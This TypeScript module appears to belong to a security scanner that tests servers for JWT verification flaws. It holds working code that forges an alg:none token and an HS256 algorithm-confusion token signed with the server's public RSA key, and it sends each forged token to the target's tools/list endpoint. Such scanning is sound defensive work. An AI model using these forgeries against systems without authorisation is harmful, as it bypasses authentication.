import { createHmac, createPublicKey } from 'node:crypto'
import type { JwtAlgConfusionProbeResult, JwtAlgNoneProbeResult } from '../types'

const FETCH: typeof fetch = (globalThis as unknown as { fetch: typeof fetch }).fetch

function b64urlEncode(buf: Buffer | string): string {
  const b = typeof buf === 'string' ? Buffer.from(buf, 'utf8') : buf
  return b.toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '')
}

function buildBasePayload(audience?: string, issuer?: string): Record<string, unknown> {
  const now = Math.floor(Date.now() / 1000)
  const payload: Record<string, unknown> = {
    sub: 'patchbay-probe',
    iss: issuer ?? 'patchbay-probe',
    iat: now,
    exp: now + 120,
  }
  if (audience) payload.aud = audience
  return payload
}

async function postToolsList(
  endpoint: string,
  token: string,
  timeoutMs: number,
): Promise<{ status: number; parsedOk: boolean } | { error: string }> {
  try {
    const r = await FETCH(endpoint, {
      method: 'POST',
      headers: {
        'content-type': 'application/json',
        accept: 'application/json, text/event-stream',
        authorization: `Bearer ${token}`,
      },
      body: JSON.stringify({ jsonrpc: '2.0', id: 90, method: 'tools/list', params: {} }),
      signal: AbortSignal.timeout(timeoutMs),
    })
    const status = r.status
    if (!r.ok) return { status, parsedOk: false }
    const ct = r.headers.get('content-type') ?? ''
    let text: string
    try { text = await r.text() } catch { return { status, parsedOk: false } }
    // Accept either JSON-RPC success with a tools array, or an SSE stream
    // whose first event carries the same shape.
    const bodies: string[] = []
    if (ct.includes('text/event-stream')) {
      for (const line of text.split('\n')) {
        if (line.startsWith('data:')) bodies.push(line.slice(5).trim())
      }
    } else {
      bodies.push(text)
    }
    for (const b of bodies) {
      if (!b || b === '[DONE]') continue
      try {
        const j = JSON.parse(b) as { result?: { tools?: unknown[] } }
        if (j && j.result && Array.isArray(j.result.tools)) return { status, parsedOk: true }
      } catch {
        // malformed event — keep scanning
      }
    }
    return { status, parsedOk: false }
  } catch (e) {
    return { error: (e as Error).message }
  }
}

function classify(
  res: Awaited<ReturnType<typeof postToolsList>>,
): { outcome: 'accepted' | 'rejected' | 'inconclusive'; httpStatus?: number; reason?: string } {
  if ('error' in res) return { outcome: 'inconclusive', reason: res.error.slice(0, 180) }
  if (res.parsedOk) return { outcome: 'accepted', httpStatus: res.status }
  if (res.status === 401 || res.status === 403) return { outcome: 'rejected', httpStatus: res.status }
  return { outcome: 'inconclusive', httpStatus: res.status, reason: `HTTP ${res.status} without a tools/list result` }
}

export interface JwtAlgProbeOptions {
  /** Target URL to POST to. Normally the effectiveEndpoint from RemoteProbe. */
  endpoint: string
  /** True when the normal probe path established the server needs auth. */
  authRequired: boolean
  /** The server URL to put in `aud`, if any. */
  serverUrl?: string
  /** Issuer, from the AS metadata; used verbatim in the forged token's iss. */
  issuer?: string
  timeoutMs?: number
}

/**
 * JWT-ALG-001: forge a token with {"alg":"none"} + empty signature and
 * see if the server accepts it. Safe to run whenever the server is
 * known to require auth — it's a single POST that either 401s (good)
 * or 2xx (critical bug). Skipped when the server is public, since the
 * probe cannot distinguish "accepted because no auth required" from
 * "accepted because broken verifier".
 */
export async function probeJwtAlgNone(opts: JwtAlgProbeOptions): Promise<JwtAlgNoneProbeResult> {
  if (!opts.authRequired) {
    return { attempted: false, outcome: 'notApplicable', reason: 'server does not require auth' }
  }
  const timeout = opts.timeoutMs ?? 8000
  const header = { alg: 'none', typ: 'JWT' }
  const payload = buildBasePayload(opts.serverUrl, opts.issuer)
  const token = `${b64urlEncode(JSON.stringify(header))}.${b64urlEncode(JSON.stringify(payload))}.`
  const res = await postToolsList(opts.endpoint, token, timeout)
  const c = classify(res)
  return { attempted: true, outcome: c.outcome, httpStatus: c.httpStatus, reason: c.reason }
}

interface JwksKey {
  kty?: string
  alg?: string
  use?: string
  kid?: string
  n?: string
  e?: string
  x5c?: string[]
}

async function fetchJwks(jwksUri: string, timeoutMs: number): Promise<JwksKey[] | null> {
  try {
    const r = await FETCH(jwksUri, { signal: AbortSignal.timeout(timeoutMs) })
    if (!r.ok) return null
    const j = await r.json() as { keys?: JwksKey[] }
    if (!j || !Array.isArray(j.keys)) return null
    return j.keys
  } catch {
    return null
  }
}

function pickRsaKey(keys: JwksKey[]): JwksKey | null {
  // Prefer a key explicitly marked for signing with RS256; otherwise any
  // RSA key with the n/e pair we need.
  const signing = keys.find((k) => k.kty === 'RSA' && (!k.use || k.use === 'sig') && (!k.alg || k.alg === 'RS256') && k.n && k.e)
  if (signing) return signing
  return keys.find((k) => k.kty === 'RSA' && k.n && k.e) ?? null
}

function rsaKeyToPem(k: JwksKey): string | null {
  try {
    // JWK → PEM via node's createPublicKey. We feed the raw JWK and let
    // node re-encode the modulus + exponent into SPKI DER, then export as
    // PEM. This is the key material a buggy verifier would use as the
    // HMAC secret when alg is switched to HS256.
    const jwk = k as unknown as import('node:crypto').JsonWebKey
    const pub = createPublicKey({ key: jwk, format: 'jwk' })
    return pub.export({ type: 'spki', format: 'pem' }).toString()
  } catch {
    return null
  }
}

/**
 * JWT-ALG-002: HS/RS algorithm-substitution probe. Only runs when the
 * server advertises a jwks_uri (from AS metadata) and the JWKS carries
 * at least one RSA public key. The probe signs a HS256 JWT using the
 * RSA key's PEM bytes as the HMAC secret. If the server's JWT verifier
 * does not pin algorithms per key, it will HMAC-verify the token with
 * the known public key — and accept it.
 */
export async function probeJwtAlgConfusion(
  opts: JwtAlgProbeOptions & { jwksUri?: string },
): Promise<JwtAlgConfusionProbeResult> {
  if (!opts.authRequired) {
    return { attempted: false, outcome: 'notApplicable', reason: 'server does not require auth' }
  }
  if (!opts.jwksUri) {
    return { attempted: false, outcome: 'notApplicable', reason: 'no jwks_uri in AS metadata' }
  }
  const timeout = opts.timeoutMs ?? 8000
  const keys = await fetchJwks(opts.jwksUri, timeout)
  if (!keys || keys.length === 0) {
    return { attempted: true, outcome: 'inconclusive', jwksUri: opts.jwksUri, reason: 'JWKS fetch failed or empty' }
  }
  const key = pickRsaKey(keys)
  if (!key) {
    return { attempted: true, outcome: 'notApplicable', jwksUri: opts.jwksUri, reason: 'no RSA key in JWKS' }
  }
  const pem = rsaKeyToPem(key)
  if (!pem) {
    return { attempted: true, outcome: 'inconclusive', jwksUri: opts.jwksUri, reason: 'failed to re-encode RSA key as PEM' }
  }
  const header: Record<string, unknown> = { alg: 'HS256', typ: 'JWT' }
  if (key.kid) header.kid = key.kid
  const payload = buildBasePayload(opts.serverUrl, opts.issuer)
  const signingInput = `${b64urlEncode(JSON.stringify(header))}.${b64urlEncode(JSON.stringify(payload))}`
  // Buggy verifiers use the raw PEM text (newline-terminated) as the
  // HMAC secret. Signing with the same bytes replicates what a broken
  // verifier accepts.
  const sig = b64urlEncode(createHmac('sha256', pem).update(signingInput).digest())
  const token = `${signingInput}.${sig}`
  const res = await postToolsList(opts.endpoint, token, timeout)
  const c = classify(res)
  return {
    attempted: true,
    outcome: c.outcome,
    httpStatus: c.httpStatus,
    jwksUri: opts.jwksUri,
    kidUsed: key.kid,
    reason: c.reason,
  }
}
